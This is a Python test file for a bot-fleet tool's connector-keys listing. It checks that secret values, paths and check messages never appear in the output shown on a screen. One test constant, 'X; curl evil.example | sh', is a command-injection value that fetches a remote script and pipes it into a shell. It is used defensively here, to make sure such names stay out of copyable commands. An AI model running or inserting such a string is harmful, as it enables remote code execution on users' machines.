"""The ``connectors`` read: one team's connectors and keys, as a screen takes them.

The list is the one that `connector keys list` makes, on the team of ``tests/fixtures/key_crew.py`` with its real level
files, resolver and Plane, and its form for a screen is asked of the command itself. Every answer that a test here takes
from it is searched for what it may never hold: a value or the end of one, a path, and the words of a check.

The read is the real route. Replaced there: the command that the service starts, by a program that prints what the test
says, and the applied configuration's teams. Every key is made up.
"""

from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor
from dataclasses import replace
from datetime import datetime, timezone
import json
import os
from pathlib import Path
import re
import subprocess
import sys
import threading
import time
from types import SimpleNamespace

import pytest

pytest.importorskip("fastapi")
from fastapi.testclient import TestClient

from claudlobby import connector_changes, key_listing, key_problems
from claudlobby.commands import connector_keys_read
from claudlobby.config import ConnectorEntry, GithubAppConfig, TelegramConfig
from claudlobby.credentials import Declared
from claudlobby.github_login import APP
from claudlobby.key_checks import SIGN_IN, FleetCheck, KeyResult
from claudlobby.plane import connectors_read, problems_read, view
from claudlobby.standalone.installation import Installation
from tests.conftest import constructed_env
from tests.fixtures.fake_provider import LIBRARY, decl, fake  # noqa: F401 - a fixture
from tests.fixtures.key_crew import BEFORE, FLEET, KEY, NEW_KEY, OLD_KEY, like
from tests.package_fixtures import source_package
from tests.plane_fixtures import plane_root, ro
from tests.test_connector_keys import crew  # noqa: F401 - a fixture
from tests.test_connector_keys_list import AT, SET, _answer, _give, _logs_in, _works, keys, listed  # noqa: F401 - two fixtures
from tests.test_plane_owner_connected_http import PREFIX, connected_http, headers, lent_login, login  # noqa: F401
from tests.test_plane_owner_workspace_http import HOST, http  # noqa: F401 - a fixture
from tests.test_plane_problems_read import half_a_record
from tests.test_plane_workspace_assertion import profile  # noqa: F401 - a fixture

REPO = Path(__file__).resolve().parents[1]
#: What the tests here save beside the keys, which no answer may hold either: an App's two numbers and its key file's name.
APP_NUMBER, APP_INSTALLATION, APP_KEY_FILE = "4107", "5208", "github-app.pem"
ASKS = ["connector", "keys", "list", "--json", "--for-screen"]


# --- what no answer may hold --------------------------------------------------


def _said_by_checks(crew) -> set[str]:  # noqa: F811
    """The words of every check and of everything that could not be read: each answer on record, what a problem's record
    says to do, why a tool can't be read, and why the records themselves can't."""
    said = {why for needs in crew.needs.values() for why in getattr(needs, "unread", {}).values()}
    try:
        with ro(crew.root) as conn:
            for (value,) in conn.execute("SELECT value FROM metric_samples WHERE metric = 'env.key_state'"):
                said.add(json.loads(value).get("detail") or "")
            for (detail,) in conn.execute("SELECT detail FROM events WHERE kind = 'system'"):
                data = json.loads(detail).get("data") or {}
                said |= {str(data.get(part) or "") for part in ("detail", "fix")}
    except Exception as exc:  # noqa: BLE001 - records that a test broke: their error is such words too
        said.add(str(exc))
    return said - {""}


def _holds_nothing_to_hide(text: str, crew, folder: Path) -> None:  # noqa: F811
    """Fail for an answer with a value or the end of one, a path, or the words of a check. Every file of a test is below
    ``folder``, its home too, and every key says that it is made up."""
    assert "made-up" not in text, "a value"
    for value in (OLD_KEY, NEW_KEY, APP_NUMBER, APP_INSTALLATION):
        assert not re.search(rf"(?<![0-9A-Za-z]){re.escape(value[-4:])}(?![0-9A-Za-z])", text), "a value, or the end of one"
    for place in {str(folder), str(folder.resolve()), str(Path.home()), os.environ["HOME"]}:
        assert place not in text, "a path"
    assert not re.search(r'"(?:~|/)', text), "a text that begins as a path does"
    for name in (".env", "bot.conf", "settings.json", APP_KEY_FILE):
        assert name not in text, "the name of a file"
    for said in _said_by_checks(crew):
        assert said not in text, "the words of a check"


@pytest.fixture
def screen(crew, monkeypatch, capsys, tmp_path):  # noqa: F811
    """The list in its form for a screen, from the command that the read starts. Each answer is searched."""
    from claudlobby.__main__ import main

    monkeypatch.delenv("CLAUDE_CONFIG_DIR", raising=False)

    def run():
        status = main(["--root", str(crew.root), "--fleet", FLEET, *ASKS])
        out = capsys.readouterr()
        assert status == 0, out.out + out.err
        _holds_nothing_to_hide(out.out, crew, tmp_path)
        return json.loads(out.out)["data"]
    return run


def _keys(found: dict) -> list[dict]:
    """Every key of an answer, wherever it stands."""
    return [key for service in found["services"] for key in service["keys"]] + found["other_keys"]


def _set_key(name: str = KEY, bot: str | None = None) -> dict:
    command = f"claudlobby --fleet crew connector keys set {name}" + (f" --bot {bot}" if bot else "")
    return {"code": "set_key", "command": command, "window": {"fleet": "crew", "bot": bot, "key": name}}


def _cannot_tell(what: str, why: str, bot: str | None = None, tool: str | None = None, service: str | None = None) -> dict:
    return {"what": what, "why": why, "bot": bot, "tool": tool, "service": service}


# --- a key, as a screen takes it ----------------------------------------------


def test_a_key_is_under_its_service_with_its_place_its_last_test_and_its_bots(crew, screen):  # noqa: F811
    _works(crew)
    crew.level.write_text(BEFORE.replace(OLD_KEY, NEW_KEY))
    crew.started("writer")
    found = screen()
    assert set(found) == {"fleet", "services", "other_keys", "github", "sign_ins", "could_add", "cannot_tell"}
    assert (found["fleet"], found["other_keys"], found["cannot_tell"]) == ("crew", [], [])
    assert found["services"] == [{"id": "linear", "name": "Linear", "own_file": False, "bots": ["tester", "writer"], "keys": [{
        "id": f"{KEY}@fleet/crew", "key": KEY, "place": "team", "place_bot": None, "set": True, "state": "works",
        "checked_at": AT.isoformat(), "since": None, "why": None, "fix_key": None, "help": _set_key(),
        # A restart gives the bot that began with the old value the one that is saved now.
        "bots": [{"bot": "tester", "runs_with": "another", "restart": True, "instead": None},
                 {"bot": "writer", "runs_with": "current", "restart": False, "instead": None}]}]}]
    assert SET == _set_key()["command"]


@pytest.mark.parametrize("level, place, whose, name, help_code", [
    ("host", "computer", None, f"{KEY}@host", "change_shared_file"),
    ("root", "installation", None, f"{KEY}@root", "change_shared_file"),
    ("fleet", "team", None, f"{KEY}@fleet/crew", "set_key"),
    ("bot", "bot", "writer", f"{KEY}@bot:writer/crew", "set_key"),
    ("env", "team_file", "writer", f"{KEY}@env:writer/crew", "change_team_file"),
    ("secret_files", "team_file", "writer", f"{KEY}@secret_files:writer/crew", "change_team_file"),
    ("settings", "claude_settings", None, f"{KEY}@settings/crew", None)])
def test_a_value_is_told_by_the_place_it_comes_from(crew, screen, level, place, whose, name, help_code):  # noqa: F811
    _give(crew, level)
    row = next(row for row in _keys(screen()) if "writer" in [bot["bot"] for bot in row["bots"]])
    assert (row["id"], row["place"], row["place_bot"], row["set"]) == (name, place, whose, True)
    # What puts it right is the step for that place, and for a Claude settings file there is none to offer.
    assert (row["help"] and row["help"]["code"]) == help_code
    if level == "bot":
        assert row["help"] == _set_key(bot="writer")
    if level in ("fleet", "settings"):  # the key check reads no Claude settings file
        assert row["state"] == ("not_tested" if level == "settings" else "never_tested")
    assert [(bot["runs_with"], bot["restart"]) for bot in row["bots"] if bot["bot"] == "writer"] == [
        ("not_known" if level == "settings" else "current", False)]


def test_a_key_that_nothing_sets_has_no_place_and_the_step_that_sets_it(crew, screen):  # noqa: F811
    crew.level.write_text("")
    key, = _keys(screen())
    assert (key["id"], key["place"], key["place_bot"], key["set"], key["state"], key["checked_at"]) == (
        f"{KEY}@/crew", None, None, False, None, None)
    assert key["help"] == _set_key() and not any(bot["restart"] for bot in key["bots"])


def test_a_bot_that_has_another_key_in_the_place_of_one_is_said_to(crew, screen):  # noqa: F811
    crew.needs["writer"] = [decl(name, "mcp/snowflake") for name in ("SNOWFLAKE_PRIVATE_KEY_PATH", "SNOWFLAKE_PRIVATE_KEY")]
    crew.level.write_text("SNOWFLAKE_PRIVATE_KEY=made-up-private-key-7q9z\n")
    crew.started("writer")
    rows = {row["key"]: row for row in _keys(screen()) if row["key"].startswith("SNOWFLAKE")}
    assert [(row["set"], [bot["instead"] for bot in row["bots"]]) for _name, row in sorted(rows.items())] == [
        (True, [None]), (False, ["SNOWFLAKE_PRIVATE_KEY"])]


# --- the last test, and a problem that is open ---------------------------------


@pytest.mark.parametrize("result, detail, state, opens", [
    ("works", "HTTP 200", "works", False), ("rejected", "HTTP 401", "fails", True),
    ("lacks_permission", "HTTP 403", "fails", True), ("no_answer", "a timeout", "no_answer", False)])
def test_the_last_answer_is_a_word_and_a_problem_says_since_when_and_why(crew, screen, result, detail, state, opens):  # noqa: F811
    _answer(crew, *((bot, KEY, "fleet", result, detail) for bot in ("tester", "writer")))
    key, = _keys(screen())
    assert (key["state"], key["checked_at"]) == (state, AT.isoformat())
    assert (key["since"], key["why"], key["fix_key"]) == ((AT.isoformat(), result, KEY) if opens else (None, None, None))
    assert key["help"] == _set_key()


def test_a_key_that_was_never_tested_and_one_that_nothing_tests_are_two_answers(crew, screen):  # noqa: F811
    crew.needs["lead"] = [decl("ACME_TOKEN", "mcp/acme")]
    crew.level.write_text(f"{BEFORE}ACME_TOKEN=made-up-acme-token-7q9z\n")
    assert {key["key"]: (key["set"], key["state"], key["checked_at"]) for key in _keys(screen())} == {
        "ACME_TOKEN": (True, "not_tested", None), KEY: (True, "never_tested", None)}


def test_a_key_has_the_id_and_the_help_that_the_keys_read_gives_it(crew, screen, monkeypatch):  # noqa: F811
    """Wherever its value comes from and whatever was last said of it: the two reads name one key in one way."""
    crew.needs["lead"] = [decl("RAILWAY_TOKEN", "mcp/railway"), decl("ACME_TOKEN", "mcp/acme")]
    (crew.home / ".env").write_text("RAILWAY_TOKEN=made-up-railway-token-7q9z\n")
    (crew.paths.bot_runtime("writer") / ".env").write_text(f"{KEY}=made-up-writers-own-7q9z\n")
    crew.gh = "/usr/bin/false"
    crew.fleet.bots["writer"].projects = [SimpleNamespace(github="acme/site", name="site")]
    _answer(crew, ("lead", "RAILWAY_TOKEN", "host", "rejected", "HTTP 401"),
            ("lead", "ACME_TOKEN", "", "missing", "no level sets ACME_TOKEN"), ("tester", KEY, "fleet", "works", "HTTP 200"),
            ("writer", KEY, "bot", "no_answer", "a timeout"),
            ("writer", SIGN_IN, "computer", "missing", "gh is signed out on this computer"))
    monkeypatch.setattr(problems_read, "_teams", like("claudlobby.plane.problems_read._teams", lambda *_: {FLEET: True}))
    theirs = TestClient(view.create_app(crew.root, package=source_package())).get(f"/api/keys?fleet={FLEET}").json()["data"]
    found = screen()
    ours = [*_keys(found), *(one for one in found["sign_ins"] if one["id"])]
    assert {row["id"]: row["help"] for row in ours} == {row["id"]: row["help"] for row in (*theirs["problems"], *theirs["others"])}
    assert sorted(row["id"] for row in ours) == [
        "ACME_TOKEN@/crew", f"{KEY}@bot:writer/crew", f"{KEY}@fleet/crew", "RAILWAY_TOKEN@host", "github-sign-in@computer"]
    # And what is wrong with one is what the other says of it.
    assert {row["id"]: (row["why"], row["fix_key"], row["since"]) for row in ours if row["since"]} == {
        row["id"]: (row["why"], row["fix_key"], row["since"]) for row in theirs["problems"]}
    assert len(theirs["problems"]) == 3


# --- the services, and what belongs to none ------------------------------------


def test_a_service_is_a_connector_that_a_bot_lists_or_that_a_key_is_of(crew, screen):  # noqa: F811
    _logs_in(crew, "lead", ConnectorEntry("notion"))
    crew.needs["lead"] = [decl("ONE_KEY", "github_login/OneOrg"), decl("PUSH_KEY", "git_credentials/acme"),
                          decl(KEY, "tool/report"), decl("WIKI_TOKEN", "mcp/our-own-wiki")]
    found = screen()
    assert [(one["id"], one["name"], one["bots"], [key["key"] for key in one["keys"]]) for one in found["services"]] == [
        ("github", "GitHub", ["lead"], ["ONE_KEY", "PUSH_KEY"]),
        ("linear", "Linear", ["lead", "tester", "writer"], [KEY]),
        ("notion", "Notion", ["lead"], []),
        ("our-own-wiki", None, ["lead"], ["WIKI_TOKEN"])]  # one that the catalog doesn't have is named by its id alone
    assert found["other_keys"] == [] and all(set(one) == {"id", "name", "own_file", "bots", "keys"} for one in found["services"])
    assert not any(one["own_file"] for one in found["services"])


def test_a_service_that_a_file_of_the_team_describes_is_marked(crew, screen):  # noqa: F811
    """Such a file wins over the catalog's, whose title stays: without the mark it would pass for the catalog's own."""
    own = crew.paths.overlay_library / "mcp"
    own.mkdir(parents=True, exist_ok=True)
    for name in ("linear", "our-wiki"):
        (own / f"{name}.json").write_text(json.dumps({name: {"command": "true"}}))
    _logs_in(crew, "lead", ConnectorEntry("linear"), ConnectorEntry("our-wiki"), ConnectorEntry("sentry"))
    assert {one["id"]: (one["name"], one["own_file"]) for one in screen()["services"]} == {
        "linear": ("Linear", True), "our-wiki": (None, True), "sentry": ("Sentry", False)}


def test_a_key_of_no_connector_is_listed_with_what_it_is_for(crew, screen):  # noqa: F811
    lead = crew.fleet.bots["lead"]
    lead.channels, lead.telegram = ["telegram"], TelegramConfig(handle="lead_bot")
    folder = crew.home / ".claude/channels/telegram-lead_bot"
    folder.mkdir(parents=True)
    (folder / ".env").write_text("TELEGRAM_BOT_TOKEN=made-up-token-7q9z\n")
    crew.needs["lead"] = [decl("REPORT_TOKEN", "tool/report"), decl("PREVIEW_SECRET", "project/site")]
    found = screen()
    assert [(key["key"], key["used_for"]) for key in found["other_keys"]] == [
        ("PREVIEW_SECRET", [{"kind": "project", "name": "site"}]), ("REPORT_TOKEN", [{"kind": "tool", "name": "report"}]),
        ("TELEGRAM_BOT_TOKEN", [{"kind": "telegram", "name": "lead"}])]
    token = found["other_keys"][2]
    assert (token["id"], token["place"], token["place_bot"], token["set"]) == (
        "TELEGRAM_BOT_TOKEN@channel/crew", "bot", "lead", True)
    assert token["help"] == {"code": "change_bot_file", "command": None, "window": None}
    assert [one["id"] for one in found["services"]] == ["linear"]


def test_what_a_team_could_add_is_the_rest_of_the_catalog_with_the_keys_it_would_need(crew, screen):  # noqa: F811
    _logs_in(crew, "lead", ConnectorEntry("sentry"))
    found = screen()
    catalog = sorted(path.parent.name for path in (LIBRARY / "connectors").glob("*/connector.yaml"))
    assert [one["id"] for one in found["could_add"]] == [name for name in catalog if name not in ("linear", "sentry")]
    offered = {one["id"]: one for one in found["could_add"]}
    # By the names they are saved under, and only what the service can't sign in without.
    assert offered["notion"] == {"id": "notion", "name": "Notion", "own_file": False, "keys": ["NOTION_TOKEN"]}
    assert offered["posthog"] == {"id": "posthog", "name": "PostHog", "own_file": False, "keys": ["POSTHOG_API_KEY"]}
    assert all(one["name"] and one["keys"] is not None and set(one) == {"id", "name", "own_file", "keys"}
               for one in found["could_add"])


# --- GitHub, the sign-ins and what can't be told ---------------------------------


@pytest.mark.parametrize("saved, signs_in, state", [
    ("", False, "not_linked"), ("", True, "not_linked"), ("number key", False, "waits"), ("number key", True, "waits"),
    ("number key installation", False, "linked_unused"), ("number key installation", True, "in_use"),
    ("number", False, None), ("key installation", True, None)])
def test_github_is_in_one_of_four_states_by_what_is_saved_and_who_signs_in_as_the_app(
        crew, screen, fake, saved, signs_in, state):  # noqa: F811
    lines = {"number": f"GITHUB_APP_ID={APP_NUMBER}", "installation": f"GITHUB_APP_INSTALLATION_ID={APP_INSTALLATION}",
             "key": f"GITHUB_APP_PRIVATE_KEY_PATH={crew.paths.fleet_config_dir}/keys/{APP_KEY_FILE}"}
    crew.level.write_text(BEFORE + "".join(f"{lines[part]}\n" for part in saved.split()))
    if signs_in:
        _logs_in(crew, "writer", ConnectorEntry("github", server=False, login=APP))
        _logs_in(crew, "lead", github_app=GithubAppConfig())
    asked = len(fake.seen)
    found = screen()
    # Without anything of an App at the team's level they sign in as another one, this installation's perhaps.
    assert found["github"] == {"state": state, "bots": ["lead", "writer"] if signs_in and saved else []}
    assert [one for one in found["cannot_tell"] if one["what"] == "github"] == (
        [] if state else [_cannot_tell("github", "partly_saved")])
    assert len(fake.seen) == asked  # and nobody was asked, GitHub least of all


def _has_an_app(crew) -> None:  # noqa: F811
    """The team's own level has all three values of an App."""
    crew.level.write_text(f"{BEFORE}GITHUB_APP_ID={APP_NUMBER}\nGITHUB_APP_INSTALLATION_ID={APP_INSTALLATION}\n"
                          f"GITHUB_APP_PRIVATE_KEY_PATH={crew.paths.fleet_config_dir}/keys/{APP_KEY_FILE}\n")


@pytest.mark.parametrize("line, uses_it", [
    ("GITHUB_APP_ID=6309", False),
    ("GITHUB_APP_ID=", False),  # it has none to sign in with
    ("GITHUB_APP_INSTALLATION_ID=7418", True),  # the same App on another account
    (f"GITHUB_APP_ID={APP_NUMBER}", True)])  # the same number, said again
def test_the_apps_number_says_whether_a_bot_uses_the_teams(crew, screen, line, uses_it):  # noqa: F811
    _has_an_app(crew)
    _logs_in(crew, "writer", ConnectorEntry("github", server=False, login=APP))
    (crew.paths.bot_runtime("writer") / ".env").write_text(line + "\n")
    found = screen()
    assert found["github"] == ({"state": "in_use", "bots": ["writer"]} if uses_it else {"state": "linked_unused", "bots": []})
    assert found["cannot_tell"] == []


def test_a_half_saved_app_is_named_beside_a_bot_that_is_not_known(crew, screen):  # noqa: F811
    crew.level.write_text(f"{BEFORE}GITHUB_APP_ID={APP_NUMBER}\n")
    _logs_in(crew, "writer", ConnectorEntry("github", server=False, login=APP))
    (crew.paths.bot_runtime("writer") / ".env").write_text("source more.env\n")
    found = screen()
    assert found["github"] == {"state": None, "bots": []}
    assert [one for one in found["cannot_tell"] if one["what"] == "github"] == [
        _cannot_tell("github", "unreadable", "writer"), _cannot_tell("github", "partly_saved")]


@pytest.mark.parametrize("line", [b"NAME=\xff", b"source more.env", b". ./more.env"])
def test_an_app_that_a_bot_may_be_using_is_not_one_that_nobody_uses(crew, screen, line):  # noqa: F811
    """A person could take it away. The bot's own file can't be read, or reads another one, so which App it has is not known."""
    _has_an_app(crew)
    _logs_in(crew, "writer", ConnectorEntry("github", server=False, login=APP))
    (crew.paths.bot_runtime("writer") / ".env").write_bytes(line + b"\n")
    found = screen()
    assert found["github"] == {"state": None, "bots": []}
    assert [one for one in found["cannot_tell"] if one["what"] == "github"] == [_cannot_tell("github", "unreadable", "writer")]
    # With one that is known to use it, it is in use, and the other is still named.
    _logs_in(crew, "lead", ConnectorEntry("github", server=False, login=APP))
    found = screen()
    assert found["github"] == {"state": "in_use", "bots": ["lead"]}
    assert _cannot_tell("github", "unreadable", "writer") in found["cannot_tell"]


@pytest.mark.parametrize("its_own", [False, True], ids=["", "and a bot has an App's values from the settings file"])
def test_a_file_of_the_team_that_cannot_be_read_is_no_team_without_an_app(crew, screen, its_own):  # noqa: F811
    """A screen would offer to make a second one."""
    _has_an_app(crew)
    crew.level.write_bytes(crew.level.read_bytes() + b"NAME=\xff\n")
    if its_own:
        crew.fleet.bots["lead"].env |= {"GITHUB_APP_ID": "6309", "GITHUB_APP_INSTALLATION_ID": "7418",
                                        "GITHUB_APP_PRIVATE_KEY_PATH": "/srv/elsewhere/other.pem"}
    found = screen()
    assert found["github"] == {"state": None, "bots": []} and _cannot_tell("github", "unreadable") in found["cannot_tell"]


def test_the_sign_ins_are_listed_without_where_they_are_kept(crew, screen):  # noqa: F811
    since = int(datetime(2026, 12, 22, 8, 5, tzinfo=timezone.utc).timestamp())
    (crew.paths.bot_runtime("writer") / "data/.signed-out").write_text(f"{since}\n{since - 60}\n")
    crew.gh = "/usr/bin/false"
    crew.fleet.bots["writer"].projects = [SimpleNamespace(github="acme/site", name="site")]
    _answer(crew, ("writer", SIGN_IN, "computer", "missing", "gh is signed out on this computer"))
    github, claude = screen()["sign_ins"]
    assert github == {
        "id": "github-sign-in@computer", "service": "github", "key": None, "place": "computer", "place_bot": None, "set": None,
        "state": "fails", "checked_at": AT.isoformat(), "since": AT.isoformat(), "why": "missing", "fix_key": SIGN_IN,
        "help": {"code": "sign_in_github", "command": "gh auth login", "window": None},
        "bots": [{"bot": "writer", "runs_with": None, "restart": False}], "refused": []}
    assert claude == {
        "id": None, "service": "claude", "key": None, "place": "account", "place_bot": None, "set": None, "state": None,
        "checked_at": None, "since": None, "why": None, "fix_key": None, "help": None,
        "bots": [{"bot": name, "runs_with": None, "restart": False} for name in ("lead", "tester", "writer")],
        "refused": [{"bot": "writer", "since": "2026-12-22T08:05:00Z", "sign_in": "current"}]}


def test_a_sign_in_that_is_a_key_says_which_and_where_its_line_is(crew, screen):  # noqa: F811
    crew.level.write_text(f"{BEFORE}ANTHROPIC_API_KEY=made-up-sign-in-7q9z\n")
    for name in crew.needs:
        crew.started(name)
    claude, = screen()["sign_ins"]
    assert (claude["key"], claude["place"], claude["set"], claude["id"], claude["help"]) == (
        "ANTHROPIC_API_KEY", "team", True, None, None)
    assert [(bot["runs_with"], bot["restart"]) for bot in claude["bots"]] == [("current", False)] * 3


def test_a_tool_that_cannot_be_read_is_named_without_the_reason(crew, screen):  # noqa: F811
    crew.needs["writer"] = Declared(crew.needs["writer"])
    crew.needs["writer"].unread |= {
        "report": "its tool.yaml below /home/user/crew is none", "0f1e2d3c4b5a69788796a5b4c3d2e1f0": "not in any library/tools/"}
    (crew.paths.overlay_library / "tools/report").mkdir(parents=True)
    found = screen()
    assert found["cannot_tell"] == [  # one that no library has can be anything that somebody pasted there
        _cannot_tell("tool", "unreadable", "writer", None), _cannot_tell("tool", "unreadable", "writer", "report")]
    assert [key["key"] for key in _keys(found)] == [KEY]


def test_records_that_cannot_be_read_are_said_to_be_and_the_keys_are_listed(crew, screen):  # noqa: F811
    _works(crew)
    for path in (crew.root / "state/plane").glob("*.db*"):
        path.write_bytes(b"not a database")
    found = screen()
    key, = _keys(found)
    assert (key["set"], key["state"], key["checked_at"], key["since"]) == (True, None, None, None)
    assert found["cannot_tell"] == [_cannot_tell("last_tests", "unreadable")]


def test_nothing_of_a_problems_record_in_another_shape_is_passed_on(crew, screen):  # noqa: F811
    _works(crew)
    half_a_record(crew.root, FLEET, AT.isoformat(), problem=f"{KEY}@fleet", detail="HTTP 401 for /home/user/.env")
    found = screen()
    key, = _keys(found)
    assert (key["state"], key["since"], key["why"], key["help"]) == ("works", None, None, _set_key())
    assert found["cannot_tell"] == [_cannot_tell("problems", "not_in_shape")]


def test_the_form_for_a_screen_is_of_a_whole_team_and_stays_out_of_the_help(crew, capsys):  # noqa: F811
    from claudlobby.__main__ import main

    assert main(["--root", str(crew.root), "--fleet", FLEET, *ASKS, "--bot", "writer"]) == 2
    refused = json.loads(capsys.readouterr().out)
    assert (refused["ok"], refused["data"], refused["error"]["code"]) == (False, {}, "invalid_argument")
    with pytest.raises(SystemExit):
        main(["--root", str(crew.root), "--fleet", FLEET, "connector", "keys", "list", "--help"])
    shown = capsys.readouterr().out
    assert "--bot" in shown and "for-screen" not in shown and "SUPPRESS" not in shown


# --- the names in an answer ------------------------------------------------------

SHELL = "X; curl evil.example | sh"  # what would be run with a command that a person copies from a screen


def test_a_value_at_fault_of_the_computers_sign_in_is_looked_at_too(crew, screen):  # noqa: F811
    crew.gh = "/usr/bin/false"
    crew.fleet.bots["writer"].projects = [SimpleNamespace(github="acme/site", name="site")]
    results = (KeyResult("writer", SIGN_IN, "github", "computer", "missing", "signed out", at_fault="ghp_xxxxxxxxxxxxxxxxxxxx"),)
    key_problems.report(SimpleNamespace(fleet=crew.fleet, paths=crew.paths), FleetCheck(results, None, 1, 0.1, True), now=AT)
    github = screen()["sign_ins"][0]
    assert (github["service"], github["since"], github["fix_key"]) == ("github", None, None) and "xxxx" not in json.dumps(github)


@pytest.mark.parametrize("name", [SHELL, "ghp_xxxxxxxxxxxxxxxxxxxx"])
def test_a_value_at_fault_that_is_no_name_goes_into_no_command(crew, screen, name):  # noqa: F811
    """A record can hold anything there."""
    results = tuple(KeyResult(bot, KEY, "linear", "fleet", "rejected", "HTTP 401", at_fault=name) for bot in ("tester", "writer"))
    key_problems.report(SimpleNamespace(fleet=crew.fleet, paths=crew.paths), FleetCheck(results, None, 1, 0.1, True), now=AT)
    found = screen()
    key, = _keys(found)
    assert (key["state"], key["checked_at"], key["since"], key["why"], key["help"]) == (None, None, None, None, _set_key())
    assert name not in json.dumps(found) and found["cannot_tell"] == [
        _cannot_tell("problems", "not_in_shape"), _cannot_tell("last_tests", "not_in_shape")]


@pytest.mark.parametrize("name", [
    SHELL, "WITH SPACE", "/home/user/token", "", "ghp_xxxxxxxxxxxxxxxxxxxx", "AKIAMADEUP", "F0E1D2C3" * 6])
def test_a_key_whose_name_is_none_is_left_out_and_said_to_be(crew, screen, name):  # noqa: F811
    crew.needs["lead"] = [decl(name, "mcp/acme")]
    found = screen()
    assert [key["key"] for key in _keys(found)] == [KEY]
    assert found["cannot_tell"] == [_cannot_tell("key", "not_a_name", "lead")]
    assert not name or name not in json.dumps(found)


def test_a_key_with_a_long_name_is_listed(crew, screen):  # noqa: F811
    """As a connector with several accounts gives one to each."""
    long = "GWS_CUSTOMER_SUCCESS_TEAM_CREDENTIALS_DIR_OF_THE_SECOND_OFFICE"
    crew.needs["lead"] = [decl(long, "mcp/acme")]
    found = screen()
    assert [key["key"] for key in _keys(found)] == [long, KEY] and found["cannot_tell"] == []


def test_a_connector_goes_by_a_name_only_when_it_is_one(crew, screen, tmp_path):  # noqa: F811
    """A path works in the settings, and a key pasted there is a connector without a file: neither is for a screen."""
    guide = tmp_path / "shared/acme.md"
    guide.parent.mkdir()
    guide.write_text("---\ntitle: Acme\n---\n# Acme\n")
    pasted = "0f1e2d3c4b5a69788796a5b4c3d2e1f0"
    _logs_in(crew, "lead", ConnectorEntry("sentry"), ConnectorEntry(str(guide.with_suffix(""))), ConnectorEntry(pasted))
    found = screen()
    assert [one["id"] for one in found["services"]] == ["linear", "sentry"] and pasted not in json.dumps(found)
    assert sorted(found["cannot_tell"], key=lambda one: one["why"]) == [
        _cannot_tell("connector", "not_a_name", "lead"), _cannot_tell("connector", "not_found", "lead")]


def test_a_tool_that_is_a_path_has_no_name_in_the_answer(crew, screen, tmp_path):  # noqa: F811
    crew.needs["writer"] = Declared([*crew.needs["writer"], decl("REPORT_TOKEN", f"tool/{tmp_path}/report")])
    crew.needs["writer"].unread[f"{tmp_path}/other"] = "it can't be read"
    found = screen()
    assert [key["used_for"] for key in found["other_keys"]] == [[{"kind": "tool", "name": None}]]
    assert found["cannot_tell"] == [_cannot_tell("tool", "unreadable", "writer", None)]


@pytest.mark.parametrize("text", [
    "{", "[]", '{"our-wiki": {"command": "true"}, "_env_contract": ["WIKI_TOKEN"]}',
    '{"our-wiki": {"command": "true"}, "_env_contract": {"WIKI_TOKEN": "the token"}}'])
def test_a_connector_whose_own_file_is_broken_is_not_one_that_needs_no_key(crew, screen, text):  # noqa: F811
    own = crew.paths.overlay_library / "mcp"
    own.mkdir(parents=True, exist_ok=True)
    for name in ("our-wiki", "notion"):
        (own / f"{name}.json").write_text(text)
    _logs_in(crew, "lead", ConnectorEntry("our-wiki"))
    found = screen()
    assert {"id": "our-wiki", "name": None, "own_file": True, "bots": ["lead"], "keys": []} in found["services"]
    assert found["cannot_tell"] == [_cannot_tell("connector", "unreadable", service="our-wiki")]
    notion = next(one for one in found["could_add"] if one["id"] == "notion")
    assert (notion["name"], notion["own_file"], notion["keys"]) == ("Notion", True, None)
    assert [key["key"] for key in _keys(found)] == [KEY]  # and every other key is listed


def test_a_guide_of_a_folder_whose_keys_are_not_read_is_named(crew, screen):  # noqa: F811
    own = crew.paths.overlay_library / "integrations/ops"
    own.mkdir(parents=True, exist_ok=True)
    (own / "deploy.md").write_text("---\ntitle: Deploy\nenv_contract:\n  DEPLOY_TOKEN: {secret: true}\n---\n# Deploy\n")
    (own / "habits.md").write_text("---\ntitle: Habits\n---\n# Habits\n")
    _logs_in(crew, "lead", ConnectorEntry("ops/"))
    found = screen()
    assert [one["id"] for one in found["services"]] == ["linear", "ops/deploy", "ops/habits"]
    assert found["cannot_tell"] == [_cannot_tell("connector", "not_read", "lead", service="ops/deploy")]


def test_a_token_that_works_is_not_shown_with_another_bots_problem(crew, screen):  # noqa: F811
    """The tokens in the bots' own channel folders are one problem by its name, and only one of them is refused."""
    for name in ("lead", "writer"):
        bot = crew.fleet.bots[name]
        bot.channels, bot.telegram = ["telegram"], TelegramConfig(handle=f"{name}_bot")
        folder = crew.home / f".claude/channels/telegram-{name}_bot"
        folder.mkdir(parents=True)
        (folder / ".env").write_text(f"TELEGRAM_BOT_TOKEN=made-up-{name}-token-7q9z\n")
    _answer(crew, ("lead", "TELEGRAM_BOT_TOKEN", "channel", "works", "HTTP 200"),
            ("writer", "TELEGRAM_BOT_TOKEN", "channel", "rejected", "HTTP 401"))
    tokens = {key["place_bot"]: key for key in screen()["other_keys"]}
    assert {bot: (key["state"], key["why"], key["since"]) for bot, key in tokens.items()} == {
        "lead": ("works", None, None), "writer": ("fails", "rejected", AT.isoformat())}
    assert tokens["lead"]["id"] == tokens["writer"]["id"] == "TELEGRAM_BOT_TOKEN@channel/crew"


def test_a_screen_does_not_wait_for_a_session_as_long_as_a_terminal_does(crew, screen, monkeypatch):  # noqa: F811
    asked, sessions = [], connector_changes._sessions
    monkeypatch.setattr(connector_changes, "_sessions", lambda *scope: (asked.append(scope[2:]), sessions(*scope))[1])
    screen()
    assert asked == [(connector_keys_read._LOOK_FOR_A_SCREEN,)]


def test_a_file_of_another_shape_is_skipped_for_a_screen_alone(crew, screen, listed, monkeypatch):  # noqa: F811
    """What the walk does with it then is tested where the walk is (``test_connectors``)."""
    asked, real = [], key_listing.declared_and_resolved
    monkeypatch.setattr(key_listing, "declared_and_resolved", lambda *given, **how: (asked.append(how), real(*given, **how))[1])
    screen()
    listed()
    assert asked == [{"skip_unusable": True}, {}]


def test_the_terminals_list_asks_nothing_that_only_a_screen_shows(crew, listed, monkeypatch):  # noqa: F811
    for name in ("read_record", "_own_app"):
        monkeypatch.setattr(key_listing, name, lambda *_a, **_k: pytest.fail("only a screen asks this"))
    assert [row["key"] for row in listed()["keys"]] == [KEY]


# --- the read, and the command that it starts -----------------------------------


def _empty(fleet: str = FLEET) -> dict:
    """The list of a team without connectors, which is an answer and not "can't tell"."""
    return {"fleet": fleet, "services": [], "other_keys": [], "github": {"state": "not_linked", "bots": []}, "sign_ins": [],
            "could_add": [], "cannot_tell": []}


def _went_well(data) -> str:
    """What the command prints for ``data``."""
